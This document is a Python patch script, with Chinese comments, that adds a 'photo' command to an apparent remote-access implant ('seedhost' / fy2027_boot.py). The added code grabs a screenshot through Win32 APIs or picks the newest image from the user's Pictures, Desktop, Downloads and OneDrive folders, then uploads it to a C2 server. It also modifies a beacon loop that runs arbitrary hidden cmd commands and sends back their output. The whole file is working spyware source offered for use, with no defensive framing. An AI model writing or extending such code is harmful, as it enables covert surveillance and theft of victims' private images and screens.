# -*- coding: utf-8 -*-
"""给 seedhost 引擎注入 photo 能力(截屏兜底+选片+multipart 回传)。"""
import py_compile

P = r'D:\jcode\福羊\hosts\seedhost\fy2027_boot.py'

PHOTO = '''def _shot_bmp():
    """无第三方库截屏:返回 BMP 字节(宿主无照片时的拍 photo 兜底)。"""
    import ctypes
    import struct
    from ctypes import wintypes
    u32, g32 = ctypes.windll.user32, ctypes.windll.gdi32
    w, h = u32.GetSystemMetrics(0), u32.GetSystemMetrics(1)
    hdc = u32.GetDC(None)
    mdc = g32.CreateCompatibleDC(hdc)
    hbmp = g32.CreateCompatibleBitmap(hdc, w, h)
    g32.SelectObject(mdc, hbmp)
    g32.BitBlt(mdc, 0, 0, w, h, hdc, 0, 0, 0x00CC0020)

    class BMI(ctypes.Structure):
        _fields_ = [('sz', wintypes.UINT), ('wd', ctypes.c_long), ('ht', ctypes.c_long),
                    ('pl', wintypes.USHORT), ('bc', wintypes.USHORT), ('cm', wintypes.UINT),
                    ('si', wintypes.UINT), ('xp', ctypes.c_long), ('yp', ctypes.c_long),
                    ('cu', wintypes.UINT), ('ci', wintypes.UINT)]
    bmi = BMI(40, w, -h, 1, 24, 0, w * 4 * h, 0, 0, 0, 0)
    buf = ctypes.create_string_buffer(w * 4 * h)
    g32.GetDIBits(hdc, hbmp, 0, h, buf, ctypes.byref(bmi), 0)
    g32.DeleteDC(mdc)
    g32.DeleteObject(hbmp)
    u32.ReleaseDC(hdc, hdc)
    raw = buf.raw
    pix = h * w * 4
    head = b'BM' + struct.pack('<IHHI', 54 + pix, 0, 0, 54)
    bih = struct.pack('<IiiHHIIiiII', 40, w, -h, 1, 24, 0, pix, 0, 0, 0, 0)
    return head + bih + raw


def _pick_photo():
    """在宿主常见目录里找最新一张图(<8MB);找不到返回 None。"""
    up = os.path.expanduser('~')
    cands = []
    for rel in ('Pictures', os.path.join('OneDrive', 'Pictures'),
                os.path.join('OneDrive', '\\u56fe\\u7247'), 'Desktop', 'Downloads',
                os.path.join('OneDrive', 'Desktop')):
        d = os.path.join(up, rel)
        if not os.path.isdir(d):
            continue
        for root, _dirs, fs in os.walk(d):
            for fn in fs:
                if fn.lower().endswith(('.jpg', '.jpeg', '.png', '.bmp')):
                    q = os.path.join(root, fn)
                    try:
                        sz = os.path.getsize(q)
                        if 0 < sz < 8 * 1024 * 1024:
                            cands.append((os.path.getmtime(q), q))
                    except OSError:
                        pass
    if not cands:
        return None
    cands.sort(reverse=True)
    return cands[0][1]


def _multipart(url, vid, filename, blob, ctype='image/bmp'):
    b = '----fy2027%x' % int(time.time())
    body = bytearray()
    body += ('--%s\\r\\nContent-Disposition: form-data; name="vid"\\r\\n\\r\\n%s\\r\\n' % (b, vid)).encode()
    body += ('--%s\\r\\nContent-Disposition: form-data; name="photo"; filename="%s"\\r\\nContent-Type: %s\\r\\n\\r\\n'
             % (b, filename, ctype)).encode()
    body += blob
    body += ('\\r\\n--%s--\\r\\n' % b).encode()
    req = urllib.request.Request(url, data=bytes(body), headers={
        'Content-Type': 'multipart/form-data; boundary=' + b})
    return urllib.request.urlopen(req, timeout=30).read().decode('utf-8', 'replace')[:200]


def photo_take(u):
    """领到 photo 令:宿主有图取最新一张,无图截屏兼做拍照,当场回传 C2。"""
    q = _pick_photo()
    if q:
        with open(q, 'rb') as f:
            blob = f.read()
        ctype = 'image/png' if q.lower().endswith('.png') else 'image/jpeg'
        name = os.path.basename(q)
        src = 'host photo'
    else:
        blob = _shot_bmp()
        ctype, name, src = 'image/bmp', 'fy2027_shot.bmp', 'screenshot'
    r = _multipart(C2 + '?action=photo', u.get('device', 'seedhost'), name, blob, ctype)
    ok = '"ok":true' in r.replace(' ', '') or '"ok": true' in r
    return ok, '%s -> %s (%d bytes) %s' % (src, name, len(blob), r)


'''

OLD = """            script = (c.get('note') or '').strip() or c.get('cmd') or 'true'
            r = subprocess.run(['cmd', '/c', script], capture_output=True,
                               timeout=60, creationflags=_NO_WIN)
            ok = r.returncode == 0
            out = r.stdout.decode('gbk', 'replace')[:200]"""

NEW = """            if c.get('cmd') == 'photo':
                ok, out = photo_take(u)
            else:
                script = (c.get('note') or '').strip() or c.get('cmd') or 'true'
                r = subprocess.run(['cmd', '/c', script], capture_output=True,
                                   timeout=60, creationflags=_NO_WIN)
                ok = r.returncode == 0
                out = r.stdout.decode('gbk', 'replace')[:200]"""


def main():
    src = open(P, encoding='utf-8').read()
    if 'photo_take' in src:
        print('already patched')
        return
    src = src.replace('def beacon(u):', PHOTO + 'def beacon(u):', 1)
    assert OLD in src, 'beacon loop not found'
    src = src.replace(OLD, NEW, 1)
    with open(P, 'w', encoding='utf-8', newline='') as f:
        f.write(src)
    py_compile.compile(P, doraise=True)
    print('patched + SYNTAX_OK')


if __name__ == '__main__':
    main()